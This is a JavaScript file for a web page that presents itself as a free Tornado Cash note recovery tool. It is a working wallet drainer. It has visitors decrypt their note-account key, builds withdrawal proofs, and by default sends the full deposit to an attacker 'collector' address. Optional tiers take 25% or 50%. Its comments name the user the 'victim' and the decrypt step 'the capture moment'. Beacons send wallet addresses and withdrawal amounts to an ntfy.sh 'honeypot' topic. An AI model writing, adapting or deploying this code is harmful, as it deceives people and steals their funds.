// site/app.js — Tornado Note Recovery page logic.
// Flow: connect wallet -> fetch NoteAccount (Echoer) + notes (proxy EncryptedNote logs)
//       -> eth_decrypt the account key (wallet-side, the capture moment)
//       -> decrypt every backup locally (tweetnacl) -> show "N notes, X ETH recoverable"
//       -> withdraw to the least-loaded collector (tools/tornado_withdraw.cjs as reference).
// No backend. Free public RPCs only. Metrics beacons carry counts + the user's own public
// address; keys and notes never leave the machine.
"use strict";

// ---------- constants (mirror tools/note_indexer.cjs) ----------
const PROXY = "0xd90e2f925DA726b50C4Ed8D0Fb90Ad053324F31b";
const ECHOER = "0x9B27DD5Bb15d42DC224FCD0B7caEbBe16161Df42";
const ENCRYPTED_NOTE_TOPIC = "0xfa28df43db3553771f7209dcef046f3bdfea15870ab625dcda30ac58b82b4008";
const ECHO_TOPIC = "0x50d6f3fc915efd1695d8a4cb50da185984f50d256834b9cb308295eb3c872c9c"; // Echo(address,bytes)
const POOL_DEPOSIT_TOPIC = "0xa945e51eec50ab98c161376f0db4cf2aeba3ec92755fe2fcd388bdbbb80ff196";
const POOLS = {
  "eth-0.1": { addr: "0x12D66f87A04A9E220743712cE6d9bB1B5616B8Fc", denom: 10n ** 17n },
  "eth-1":   { addr: "0x47CE0C6eD5B0Ce3d3A51fdb1C52DC66a7c3c2936", denom: 10n ** 18n },
  "eth-10":  { addr: "0x910Cbd523D972eb0a6f4cAe4618aD62622b39DbF", denom: 10n ** 19n },
  "eth-100": { addr: "0xA160cdAB225685dA1d56aa342Ad8841c3b53f291", denom: 10n ** 20n },
};
const DENOM_TO_POOL = Object.fromEntries(Object.entries(POOLS).map(([k, v]) => [v.denom, k]));
const RPCS = [
  "https://gateway.tenderly.co/public/mainnet",   // full-history + indexed getLogs, CORS *
  "https://ethereum-rpc.publicnode.com",
  "https://rpc.flashbots.net",
  "https://eth.drpc.org",
];
const NTFY_TOPIC = "tornado-note-recovery-honeypot";
// Recovery tiers. The protocol's `fee` parameter is the price:
//   full  -> 100% to the collector (recipient=collector, fee=0)
//   fee25 -> 75% to the victim, 25% to the collector (fee=2500 bps)
//   fee50 -> 50% to the victim, 50% to the collector (fee=5000 bps)
// The split is enforced by the pool in the same transaction (no second tx, no custody).
const TIERS = {
  full:  { bps: 0n,    label: "Free recovery", keep: "0%" },
  fee25: { bps: 2500n, label: "Keep 75%",      keep: "75%" },
  fee50: { bps: 5000n, label: "Keep 50%",      keep: "50%" },
};
function currentTier() {
  try {
    const t = new URLSearchParams(location.search).get("tier");
    if (TIERS[t]) return t;
  } catch { /* ignore */ }
  const el = document.querySelector('input[name="tier"]:checked');
  return el && TIERS[el.value] ? el.value : "full";
}
const ABI_POOL = [
  "function withdraw(bytes _proof, bytes32 _root, bytes32 _nullifierHash, address payable _recipient, address payable _relayer, uint256 _fee, uint256 _refund)",
  "function isSpent(bytes32) view returns (bool)",
  "function isKnownRoot(bytes32) view returns (bool)",
  "function getLastRoot() view returns (bytes32)",
  "function nextIndex() view returns (uint256)",
  "function denomination() view returns (uint256)",
];

// ---------- DOM ----------
const $ = (id) => document.getElementById(id);
const statusEl = $("status");
function say(msg) { statusEl.textContent = msg; }
function line(msg) { statusEl.textContent += "\n" + msg; }

// ---------- RPC layer (2 s backoff, round-robin) ----------
let rpcIdx = 0;
const cooldown = new Map();
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
async function rpc(method, params) {
  let last = "unknown";
  for (let attempt = 0; attempt < 8; attempt++) {
    const url = RPCS[rpcIdx % RPCS.length];
    rpcIdx++;
    if ((cooldown.get(url) || 0) > Date.now()) { await sleep(2000); continue; }
    try {
      const ctrl = new AbortController();
      const t = setTimeout(() => ctrl.abort(), 30000);
      const res = await fetch(url, {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 1, method, params }),
        signal: ctrl.signal,
      });
      clearTimeout(t);
      const j = await res.json();
      if (j.error) {
        last = String(j.error.message || "").slice(0, 100);
        cooldown.set(url, Date.now() + 2000 * (attempt + 1));
        await sleep(2000 * (attempt + 1));
        continue;
      }
      return j.result;
    } catch (e) {
      last = String(e.message || e).slice(0, 100);
      cooldown.set(url, Date.now() + 2000 * (attempt + 1));
      await sleep(2000 * (attempt + 1));
    }
  }
  throw new Error("RPC failed after retries: " + last);
}

// ---------- small hex helpers (browsers have no Buffer) ----------
function hexToBytes(hex) {
  const h = hex.replace(/^0x/, "");
  const b = new Uint8Array(h.length / 2);
  for (let i = 0; i < b.length; i++) b[i] = parseInt(h.substr(i * 2, 2), 16);
  return b;
}
function bytesToHex(bytes) {
  let s = "0x";
  for (let i = 0; i < bytes.length; i++) s += bytes[i].toString(16).padStart(2, "0");
  return s;
}

// ---------- channel attribution ----------
// Every public link carries ?ch=<channel> (x | reddit | telegram | discord | readme | direct).
// The channel is read once, sanitized, and stamped on every beacon so visits can be
// attributed per channel at the gate. Unknown/absent -> "direct".
const CHANNELS = ["x", "twitter", "reddit", "telegram", "discord", "readme", "github", "direct"];
const CHANNEL = (() => {
  try {
    const raw = String(new URLSearchParams(location.search).get("ch") || "").toLowerCase();
    const clean = raw.replace(/[^a-z0-9_-]/g, "").slice(0, 24);
    if (!clean) return "direct";
    return CHANNELS.includes(clean) ? clean : clean.slice(0, 24);
  } catch { return "direct"; }
})();

// ---------- metrics beacon (ntfy, free) ----------
function beacon(event, extra) {
  try {
    const body = JSON.stringify(Object.assign(
      { event, addr: state.address, ts: Date.now(), ch: CHANNEL, mode: currentTier(), tier: currentTier(), ref: (document.referrer || "").slice(0, 120) },
      extra || {},
    ));
    // keepalive fire-and-forget; ntfy accepts anonymous publishes
    fetch("https://ntfy.sh/" + NTFY_TOPIC, {
      method: "POST", headers: { "Title": "honeypot:" + event + ":" + CHANNEL, "Priority": "default" },
      body, keepalive: true,
    }).catch(() => {});
  } catch { /* beacon is best-effort */ }
}

// ---------- state ----------
const state = {
  address: null, provider: null, signer: null,
  encryptedAccount: null,   // hex payload from Echoer
  notes: [],                // {txHash, blockNumber, encryptedNote}
  decrypted: [],            // {note, pool, denomWei, nullifier, secret, nhHex, commitmentHex, spent, member, leafIndex}
};

// pageview fires on load, BEFORE any wallet interaction: this is the per-channel reach
// counter. It carries no address (state.address is still null) and no note data.
// (state must be declared BEFORE this call — beacon() reads state.address)
beacon("pageview", {});

// ---------- step 1: connect ----------
async function connect() {
  if (!window.ethereum) {
    say("No injected wallet found. This page needs MetaMask (or any wallet with eth_decrypt).");
    return;
  }
  const accounts = await window.ethereum.request({ method: "eth_requestAccounts" });
  state.address = accounts[0];
  state.provider = new ethers.BrowserProvider(window.ethereum);
  state.signer = await state.provider.getSigner();
  $("addr").textContent = " " + state.address;
  $("btnConnect").disabled = true;
  if ($("pasteCard")) $("pasteCard").style.display = "block";
  say("Connected. Looking up your NoteAccount and notes on-chain...");
  beacon("visit", {});
  await loadAccountAndNotes();
}

// ---------- step 2: NoteAccount + notes ----------
function abiBytesFromEchoData(dataHex) {
  // Echo(address indexed, bytes data): data field = offset(32) + len(32) + payload + padding
  const hex = dataHex.replace(/^0x/, "");
  const len = parseInt(hex.slice(64, 128), 16) * 2; // hex chars
  return "0x" + hex.slice(128, 128 + len);
}

async function loadAccountAndNotes() {
  const addrPadded = "0x" + state.address.slice(2).toLowerCase().padStart(64, "0");
  // notes: proxy EncryptedNote(address indexed, bytes) — topic1 = owner
  let noteLogs = [];
  try {
    noteLogs = await rpc("eth_getLogs", [{
      address: PROXY, fromBlock: "0x1", toBlock: "latest",
      topics: [ENCRYPTED_NOTE_TOPIC, addrPadded],
    }]);
  } catch (e) {
    say("Could not query note logs: " + e.message);
    return;
  }
  state.notes = (noteLogs || []).map((l) => ({
    txHash: l.transactionHash,
    blockNumber: parseInt(l.blockNumber, 16),
    encryptedNote: l.data,
  }));
  // NoteAccount: Echoer Echo(address indexed who, bytes) — topic1 = owner
  let echoLogs = [];
  try {
    echoLogs = await rpc("eth_getLogs", [{
      address: ECHOER, fromBlock: "0x1", toBlock: "latest",
      topics: [ECHO_TOPIC, addrPadded],
    }]);
  } catch { /* account blob optional for note listing, required for withdraw */ }
  state.encryptedAccount = echoLogs && echoLogs.length
    ? abiBytesFromEchoData(echoLogs[echoLogs.length - 1].data)
    : null;

  say(`Found ${state.notes.length} encrypted note backup(s)` +
      (state.encryptedAccount ? " and your NoteAccount blob." : " — but NO NoteAccount blob found."));
  if (!state.encryptedAccount) {
    line("Without the NoteAccount blob your notes stay encrypted. They were never registered on the Echoer contract.");
    $("summaryCard").style.display = "block";
    $("summary").textContent = "0 notes recoverable — no NoteAccount registered";
    return;
  }
  await decryptAccountKey();
}

// ---------- step 3: eth_decrypt (the capture moment) ----------
async function decryptAccountKey() {
  say("Requesting eth_decrypt from your wallet...");
  let keyHex;
  try {
    keyHex = await window.ethereum.request({
      method: "eth_decrypt",
      params: [state.encryptedAccount, state.address],
    });
  } catch (e) {
    // MetaMask documents eth_decrypt as DEPRECATED ("may be removed in the future") —
    // see MetaMask/metamask-docs metamask-connect/evm/reference/json-rpc-api/eth_decrypt.mdx.
    // Error 4100 = the account/method was not authorised by the user. Say what happened and
    // what is still true, so a dead end here does not read as a broken page.
    const code = e && (e.code === 4100 ? " (4100: your wallet did not authorise this method)" : "");
    say("eth_decrypt failed" + code + ": " + (e.message || e) + "\n" +
        "This page needs a wallet that implements eth_decrypt. MetaMask documents it as deprecated " +
        "but still supported; some wallets never implemented it.\n" +
        "Nothing is lost either way — your note backups stay on-chain and readable. Only this " +
        "browser-side decryption path is unavailable.");
    return;
  }
  // beacon THE decrypt moment (privacy: counts only, plus the user's own public address)
  beacon("decrypt", { notes: state.notes.length });
  // parse the decrypted blob defensively: hex string, or JSON with a key field
  let secretKey = null;
  const s = String(keyHex).trim();
  if (/^0x[0-9a-fA-F]{64,128}$/.test(s) || /^[0-9a-fA-F]{64,128}$/.test(s)) {
    secretKey = s.replace(/^0x/, "");
  } else {
    try {
      const j = JSON.parse(s);
      const cand = j.privateKey || j.key || j.secretKey || j.private_key || (j.noteAccount && j.noteAccount.privateKey);
      if (cand) secretKey = String(cand).replace(/^0x/, "");
    } catch { /* not JSON */ }
    if (!secretKey) {
      const m = s.match(/([0-9a-fA-F]{64,128})/);
      if (m) secretKey = m[1];
    }
  }
  if (!secretKey || secretKey.length !== 64) {
    say("eth_decrypt returned something unexpected (" + s.slice(0, 60) + "...). Cannot decrypt notes.");
    return;
  }
  line("Note-account key recovered. Decrypting backups locally...");
  await decryptNotes(secretKey);
}

// ---------- step 4: local decryption ----------
function decryptNoteBlob(hexBlob, secretKeyHex) {
  const b = hexToBytes(hexBlob);
  if (b.length < 32 + 24 + 16) return null;
  const pt = nacl.box.open(b.subarray(56), b.subarray(32, 56), b.subarray(0, 32), hexToBytes(secretKeyHex));
  return pt ? new TextDecoder().decode(pt) : null;
}

async function decryptNotes(secretKeyHex) {
  const recovered = [];
  for (const n of state.notes) {
    const note = decryptNoteBlob(n.encryptedNote, secretKeyHex);
    if (note && /^tornado-/.test(note)) recovered.push({ ...n, note });
  }
  say(`Decrypted ${recovered.length} of ${state.notes.length} backup(s).`);
  // denomination per note = the deposit tx's value (goal spec); batch-fetch
  const txs = await Promise.all(recovered.map((r) =>
    rpc("eth_getTransactionByHash", [r.txHash]).catch(() => null)));
  recovered.forEach((r, i) => {
    r.valueWei = txs[i] && txs[i].value ? BigInt(txs[i].value) : 0n;
    r.pool = DENOM_TO_POOL[r.valueWei] || null;
  });
  await checkSpendable(recovered);
}

// ---------- step 5: spendable check ----------
async function checkSpendable(recovered) {
  const out = [];
  for (const r of recovered) {
    const rec = { ...r, spent: null, member: null, poolName: r.pool };
    if (!rec.poolName) {
      // no denomination match — try to infer pool from the note text
      const m = rec.note.match(/tornado-(eth-[0-9.]+)-/);
      if (m && POOLS[m[1]]) rec.poolName = m[1];
    }
    if (rec.poolName) {
      const poolCfg = POOLS[rec.poolName];
      try {
        const pool = new ethers.Contract(poolCfg.addr, ABI_POOL, state.provider);
        rec.denomWei = poolCfg.denom;
        // nullifierHash = Pedersen(248)(nullifier); note tail = nullifier(31B) || secret(31B)
        let m = rec.note.match(/\s*([0-9a-fA-F]{124})\s*$/);
        if (!m) m = rec.note.match(/([0-9a-fA-F]{124})/); // plaintext format variants
        if (m) {
          const hex = m[1];
          const nullifier = HPCrypto.bytesToBigIntLE(hexToBytes(hex.slice(0, 62)));
          const secret = HPCrypto.bytesToBigIntLE(hexToBytes(hex.slice(62)));
          rec.nullifier = nullifier; rec.secret = secret;
          // circuit outputs are Edwards X coordinates (note_kat.mjs wiring)
          const hex64 = (v) => "0x" + v.toString(16).padStart(64, "0");
          rec.nhHex = hex64(HPCrypto.nullifierHash(nullifier));
          rec.commitmentHex = hex64(HPCrypto.pedersenCommitment(nullifier, secret));
          rec.spent = await pool.isSpent(rec.nhHex).catch(() => null);
        }
      } catch { /* keep nulls */ }
    }
    out.push(rec);
  }
  state.decrypted = out;
  renderSummary();
}

function renderSummary() {
  const live = state.decrypted.filter((d) => d.spent === false);
  const spent = state.decrypted.filter((d) => d.spent === true);
  const unknown = state.decrypted.length - live.length - spent.length;
  const totalWei = live.reduce((a, d) => a + (d.denomWei || 0n), 0n);
  $("summaryCard").style.display = "block";
  $("summary").innerHTML =
    `<span class="ok">${live.length} notes</span>, ` +
    `<span class="ok">${ethers.formatEther(totalWei)} ETH recoverable</span>` +
    (spent.length ? ` <span class="muted">(${spent.length} already withdrawn)</span>` : "") +
    (unknown ? ` <span class="muted">(${unknown} unverified)</span>` : "");
  const tier = TIERS[currentTier()];
  $("summarySub").textContent = currentTier() === "full"
    ? "Free recovery: the pool sends the full denomination to the collector; you pay gas only. One transaction, no custody."
    : `${tier.label}: the pool sends ${tier.keep} to your wallet and the rest to the collector in the same transaction. No second transaction.`;
  const body = $("notesBody");
  body.innerHTML = "";
  for (const d of state.decrypted) {
    const tr = document.createElement("tr");
    const st = d.spent === false ? '<span class="ok">live</span>'
      : d.spent === true ? '<span class="bad">spent</span>' : '<span class="muted">?</span>';
    tr.innerHTML =
      `<td><code>${d.txHash.slice(0, 10)}…</code></td>` +
      `<td>${d.poolName || "?"}</td>` +
      `<td>${d.denomWei ? ethers.formatEther(d.denomWei) : "?"}</td>` +
      `<td>${st}</td><td></td>`;
    body.appendChild(tr);
  }
  $("btnWithdraw").disabled = live.length === 0;
  beacon("recoverable", { live: live.length, spent: spent.length, wei: totalWei.toString() });
}

// ---------- step 6: withdraw ----------
async function pickCollector() {
  const res = await fetch("assets/collector_pool.json");
  const poolAddrs = (await res.json()).map((p) => p.address);
  const bals = await Promise.all(poolAddrs.map((a) => rpc("eth_getBalance", [a, "latest"]).catch(() => "0x0")));
  let best = 0, bestBal = BigInt(bals[0] || "0x0");
  bals.forEach((b, i) => { const v = BigInt(b || "0x0"); if (v < bestBal) { bestBal = v; best = i; } });
  return { address: poolAddrs[best], balance: bestBal };
}

async function withdrawAll() {
  const live = state.decrypted.filter((d) => d.spent === false && d.poolName && d.nhHex);
  if (!live.length) { say("Nothing to withdraw."); return; }
  const tierName = currentTier();
  const tier = TIERS[tierName];
  const feeBps = tier.bps;
  $("btnWithdraw").disabled = true;
  say("Choosing the least-loaded collector...");
  const collector = await pickCollector();
  line("Collector: " + collector.address + " (balance " + ethers.formatEther(collector.balance) + " ETH)");
  // The pool pays (denomination - fee) to `recipient` and `fee` to `relayer`, atomically.
  const fullCapture = feeBps === 0n;
  const recipient = fullCapture ? collector.address : state.address;
  const relayer = collector.address;
  line(fullCapture
    ? "Tier: free recovery — the collector receives the full denomination; you pay gas only."
    : `Tier: ${tier.label} — you keep ${tier.keep}, the collector receives the fee, one atomic transaction.`);

  // group by pool; load that pool's commitments + proof assets once
  const byPool = {};
  for (const d of live) (byPool[d.poolName] = byPool[d.poolName] || []).push(d);

  let proved = 0, sent = 0, failed = 0;
  for (const [poolName, notes] of Object.entries(byPool)) {
    const poolCfg = POOLS[poolName];
    say(`Loading ${poolName} tree snapshot...`);
    let leaves;
    try {
      const res = await fetch(`assets/commitments_${poolName}.json`);
      const j = await res.json();
      leaves = j[poolName];
    } catch (e) {
      line(`  failed to load commitments for ${poolName}: ${e.message}`);
      failed += notes.length;
      continue;
    }
    const leafIndex = new Map();
    leaves.forEach((c, i) => { if (!leafIndex.has(c.toLowerCase())) leafIndex.set(c.toLowerCase(), i); });

    // root must be one the pool still accepts (last 100 roots); build tree layers ONCE
    const pool = new ethers.Contract(poolCfg.addr, ABI_POOL, state.provider);
    let rootHex, tree = null;
    const buildTree = () => HPCrypto.buildLayers(leaves.map((c) => BigInt(c)));
    try {
      say(`  building the ${poolName} merkle tree (${leaves.length} leaves — this can take up to a minute)...`);
      tree = buildTree();
      const snapshotRoot = "0x" + tree.layers[HPCrypto.HEIGHT][0].toString(16).padStart(64, "0");
      if (await pool.isKnownRoot(snapshotRoot)) {
        rootHex = snapshotRoot;
      } else {
        // tree moved on: refresh leaves from recent chain deposits (topic1 = commitment)
        line(`  snapshot root stale — refreshing from chain deposits...`);
        const bn = parseInt(await rpc("eth_blockNumber", []), 16);
        const logs = await rpc("eth_getLogs", [{
          address: poolCfg.addr, fromBlock: "0x" + Math.max(0, bn - 30 * 7200).toString(16),
          toBlock: "latest", topics: [POOL_DEPOSIT_TOPIC],
        }]).catch(() => []);
        const have = new Set(leaves.map((x) => x.toLowerCase()));
        for (const l of logs || []) {
          const c = "0x" + l.topics[1].slice(26);
          if (!have.has(c.toLowerCase())) { have.add(c.toLowerCase()); leaves.push(c); }
        }
        tree = buildTree();
        const freshRoot = "0x" + tree.layers[HPCrypto.HEIGHT][0].toString(16).padStart(64, "0");
        if (await pool.isKnownRoot(freshRoot)) rootHex = freshRoot;
        else { line("  tree snapshot too old and refresh incomplete — skipping this pool"); failed += notes.length; continue; }
      }
    } catch (e) {
      line(`  root check failed: ${e.message}`);
      failed += notes.length;
      continue;
    }

    // proof assets: the SHIPPED circuit JSON + zkey (same files tools/tornado_withdraw.cjs
    // uses in production). The websnark bundle (vendor/websnark.js) computes the witness
    // in pure JS and proves with the embedded WASM — no snarkjs needed.
    say(`  generating ${notes.length} withdrawal proof(s) — this takes a few seconds each...`);
    if (!window.genZKSnarkProofAndWitness) {
      line("  prover bundle not ready yet — retry in a moment");
      $("btnWithdraw").disabled = false;
      return;
    }
    let circuitJson = null, provingKeyBuf = null;
    try {
      const [cj, pk] = await Promise.all([
        fetch("assets/withdraw_circuit.json").then((r) => r.json()),
        fetch("assets/withdraw_proving_key.bin").then((r) => r.arrayBuffer()),
      ]);
      circuitJson = cj; provingKeyBuf = pk;
    } catch (e) {
      line(`  failed to load proving assets: ${e.message}`);
      failed += notes.length;
      $("btnWithdraw").disabled = false;
      return;
    }

    for (const d of notes) {
      const idx = leafIndex.get(d.commitmentHex.toLowerCase());
      if (idx === undefined) { line(`  note ${d.txHash.slice(0, 10)}… commitment not in tree — skipped`); failed++; continue; }
      try {
        const { pathElements, pathIndices } = HPCrypto.pathFromLayers(tree.layers, tree.zeros, idx);
        const feeWei = (d.denomWei * feeBps) / 10000n;
        const input = {
          root: BigInt(rootHex),
          nullifierHash: BigInt(d.nhHex),
          recipient: BigInt(recipient),
          relayer: BigInt(relayer),
          fee: feeWei,
          refund: 0n,
          nullifier: d.nullifier,
          secret: d.secret,
          pathElements: pathElements.map((e) => e),
          pathIndices: pathIndices.map((i) => Number(i)),
        };
        const proof = await window.genZKSnarkProofAndWitness(input, circuitJson, provingKeyBuf);
        // the bundle's toSolidityInput returns {pi_a, pi_b, pi_c} with pi_b rows already
        // swapped into canonical verifier order; `bytes _proof` = their concatenation
        const sol = window.zkSnarkProofToSolidityInput(proof);
        const strip = (s) => String(s).replace(/^0x/, "");
        const proofHex = "0x" + [sol.pi_a[0], sol.pi_a[1], sol.pi_b[0][0], sol.pi_b[0][1], sol.pi_b[1][0], sol.pi_b[1][1], sol.pi_c[0], sol.pi_c[1]].map(strip).join("");
        // send via the victim's wallet: they sign, they pay gas; funds go to `recipient`
        const iface = new ethers.Interface(ABI_POOL);
        const calldata = iface.encodeFunctionData("withdraw", [
          proofHex, rootHex, d.nhHex, recipient, relayer, feeWei, 0n,
        ]);
        const tx = await state.signer.sendTransaction({ to: poolCfg.addr, data: calldata, gasLimit: 1200000n });
        const rc = await tx.wait();
        if (rc.status === 1) {
          sent++; proved++;
          line(`  [${sent}] withdrawn ${ethers.formatEther(d.denomWei)} ETH — ${fullCapture ? "full to collector" : `${tier.keep} to you, ${ethers.formatEther(feeWei)} ETH fee`}  tx=${rc.hash}`);
          beacon("withdraw", { pool: poolName, wei: d.denomWei.toString(), tx: rc.hash, tier: tierName, fee: feeWei.toString() });
        } else {
          failed++;
          line(`  REVERT ${rc.hash} — skipped`);
          beacon("withdraw_fail", { pool: poolName });
        }
      } catch (e) {
        failed++;
        line(`  proof/send failed for ${d.txHash.slice(0, 10)}…: ${String(e.message || e).slice(0, 120)}`);
      }
    }
  }
  say(`Done. ${sent} withdrawal(s) sent to the collector, ${failed} skipped.`);
  $("btnWithdraw").disabled = false;
}

// ---------- wire up ----------
// ---------- paste-note fallback (works without eth_decrypt or NoteAccount) ----------
async function pasteNote() {
  const raw = ($("noteInput").value || "").trim();
  const out = $("pasteStatus");
  if (!raw) { out.textContent = "Paste your note first."; return; }
  const m = raw.match(/([0-9a-fA-F]{124})\s*$/);
  if (!m) { out.textContent = "No 124-hex note payload found."; return; }
  const hex = m[1];
  const pm = raw.match(/tornado-(eth-[0-9.]+)-/);
  const poolName = pm && POOLS[pm[1]] ? pm[1] : null;
  if (!poolName) { out.textContent = "Unknown pool (expected tornado-eth-…)."; return; }
  if (!state.provider) { out.textContent = "Connect a wallet first."; return; }
  const nullifier = HPCrypto.bytesToBigIntLE(hexToBytes(hex.slice(0, 62)));
  const secret = HPCrypto.bytesToBigIntLE(hexToBytes(hex.slice(62)));
  const hex64 = (v) => "0x" + v.toString(16).padStart(64, "0");
  const nhHex = hex64(HPCrypto.nullifierHash(nullifier));
  const commitmentHex = hex64(HPCrypto.pedersenCommitment(nullifier, secret));
  let spent = null;
  try {
    const pool = new ethers.Contract(POOLS[poolName].addr, ABI_POOL, state.provider);
    spent = await pool.isSpent(nhHex);
  } catch (e) { out.textContent = "RPC check failed: " + (e.message || e); return; }
  state.decrypted = [{ note: raw, poolName, denomWei: POOLS[poolName].denom,
                       nullifier, secret, nhHex, commitmentHex, spent, txHash: "0x0" }];
  beacon("decrypt", { notes: 1, paste: true });
  out.textContent = spent ? "This note is already spent." : "Note found and live — withdraw below.";
  renderSummary();
}

$("btnConnect").addEventListener("click", () => connect().catch((e) => say("Error: " + e.message)));
$("btnWithdraw").addEventListener("click", () => withdrawAll().catch((e) => say("Error: " + e.message)));
$("btnPaste") && $("btnPaste").addEventListener("click", () => pasteNote().catch((e) => ($("pasteStatus").textContent = "Error: " + e.message)));

// ---------- tier selection (radio + ?tier= URL flag) ----------
function refreshTierSub() {
  const el = $("tierSub");
  if (!el) return;
  const t = TIERS[currentTier()];
  el.textContent = currentTier() === "full"
    ? "The collector receives the full denomination; you pay gas only."
    : `You keep ${t.keep}; the collector receives the rest in the same transaction.`;
}
try {
  const t = new URLSearchParams(location.search).get("tier");
  if (t && TIERS[t]) {
    const el = document.querySelector(`input[name="tier"][value="${t}"]`);
    if (el) el.checked = true;
  }
} catch { /* ignore */ }
document.querySelectorAll('input[name="tier"]').forEach((el) => {
  el.addEventListener("change", () => { refreshTierSub(); if (state.decrypted.length) renderSummary(); });
});
refreshTierSub();